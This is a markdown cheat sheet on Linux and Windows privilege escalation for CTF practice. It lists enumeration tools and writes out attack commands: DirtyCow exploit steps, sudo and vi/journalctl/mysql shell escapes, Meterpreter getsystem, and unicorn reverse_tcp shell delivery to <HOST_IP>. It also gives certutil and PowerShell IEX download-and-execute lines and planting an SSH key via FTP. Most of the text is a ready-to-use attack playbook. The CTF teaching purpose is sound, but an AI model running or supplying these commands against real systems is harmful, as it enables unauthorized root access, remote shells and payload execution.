# Privilege Escalation

Enumeration scripts, kernel exploits, sudo/cron abuse and file transfer on Linux and Windows.

## 🧰 Standard Scripts for Enumeration (CTF Cheatsheet)

Use these tools to automate **privilege escalation**, **system enumeration**, and **data decoding**—critical for post-exploitation in CTFs.

---

### 🐧 Linux Enumeration

- 🔍 [**LinEnum**](https://github.com/rebootuser/LinEnum)  
  - Automates full Linux system enumeration—users, crons, SUIDs, kernels.

- 🧠 [**LinuxPrivChecker**](https://github.com/sleventyeleven/linuxprivchecker)  
  - Python-based privilege escalation checker (great for local root).

- 🧾 [**Unix-PrivEsc-Check**](https://github.com/pentestmonkey/unix-privesc-check)  
  - Shell script that checks common privilege escalation vectors.

- 📋 [**PEASS-ng (Linux)**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)  
  - `linpeas.sh` – Most comprehensive local enumeration script.

---

### 🪟 Windows Enumeration

- 🔎 [**JAWS**](https://github.com/411Hall/JAWS)  
  - PowerShell script to scan Windows for escalation paths.

- 📋 [**PEASS-ng (Windows)**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)  
  - `winPEAS.exe` – Deep enumeration of Windows services, tasks, misconfigs.

---

### 🕵️ Runtime Process/Job Monitoring

- ⏱️ [**pspy**](https://github.com/DominicBreuker/pspy)  
  - Observe **cronjobs**, **timed scripts**, or **root-executed processes** without root.

---

### ⚙️ Exploit Execution Help

- 🔓 [**GTFOBins**](https://gtfobins.github.io/)  
  - Helps exploit `sudo`, `setuid`, and capability binaries for privilege escalation.

- 📑 [**LOLBAS**](https://lolbas-project.github.io/)  
  - Windows equivalent to GTFOBins—enumerate and abuse trusted binaries.

---

### 🧬 Data Analysis & Decoding

- 🧪 [**CyberChef**](https://github.com/gchq/CyberChef)  
  - "The Cyber Swiss Army Knife" for base64, hex, XOR, encodings, regex, and more.  
  - Web Version: [CyberChef Online](https://gchq.github.io/CyberChef/)

---

## 🎯 Pro Tips for CTFs:

- Always upload and run **LinEnum or linpeas** immediately after initial shell.
- Combine **pspy + GTFOBins** for powerful cron-based privilege escalation.
- Use **CyberChef** to reverse obfuscation or decode multi-layered strings fast.

---

## 🐮 DirtyCow (Linux Privilege Escalation)

Exploit older Linux kernels with [DirtyCow](https://dirtycow.ninja/):  
👉 PoC Code: [dirty.c](https://github.com/FireFart/dirtycow/blob/master/dirty.c)

```bash
gcc -pthread dirty.c -o dirtycow
./dirtycow
su firefart  # Password: dirtycow
```

---

## 🔐 Sudo Exploitation

Check sudo privileges:

```bash
sudo -l
```

Common exploit patterns:

```bash
sudo -u <target_user> /bin/bash
sudo cat /root/root.txt
sudo -u#-1 /bin/bash  # Bypass !root restrictions
```

---

## 🪟 Windows Privilege Escalation

**In Meterpreter:**

```bash
getsystem
background
use post/multi/recon/local_exploit_suggestor
set session 1
run
```

🔍 Other Tools:

- [Sherlock (Privilege Suggestor)](https://github.com/rasta-mouse/Sherlock)
- [FuzzySec PrivEsc Guide](https://www.fuzzysecurity.com/tutorials/16.html)

🧬 Migrate Process:

```bash
migrate <PID>
```

**Shell Delivery:**

```bash
/opt/unicorn/unicorn.py windows/meterpreter/reverse_tcp <HOST_IP> 3333
msfconsole -r unicorn.rc
```

---

## 🛢️ MySQL & VIM Privilege Escalation

**MySQL Shell:**

```sql
mysql> \! /bin/sh
```

**VIM Shell:**

```bash
sudo /usr/bin/vi /file/path
# Press ESC, then type:
:!/bin/bash
```

---

## ⏱️ Cron Job Exploitation

Monitor system jobs:

```bash
tail -f /var/log/syslog
```

Override input:

```bash
echo 'url = "file:///root/root.txt"' > input
```

---

## 📜 Exploiting More / Less or Journalctl

If executed via a privileged script:

```bash
!/bin/bash
```

Example within VIM/Journalctl:

```bash
sudo /usr/bin/journalctl -n5 -unostromo.service
# Then type !/bin/bash
```

---

## 🧬 Improve Reverse Shell

```bash
python3 -c "import pty; pty.spawn('/bin/bash')"
# Press CTRL+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 📂 Transfer Files (Host → Victim)

**Linux:**

```bash
python3 -m http.server
wget http://<HOST_IP>:8000/file.sh
```

**Windows:**

```bash
certutil -urlcache -f http://<HOST_IP>/payload.exe payload.exe
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://<HOST_IP>:8000/script.ps1')"
```

---

## 📁 FTP Access

If login successful:

```bash
put id_rsa.pub
rename id_rsa.pub .ssh/authorized_keys
```

---

## 🕵️ Reconnoitre – Enumeration Automation

Multi-threaded recon and service enumeration:
👉 [Reconnoitre Tool](https://github.com/codingo/Reconnoitre)

```bash
reconnoitre -t <TARGET_IP> -o `pwd` --services
```
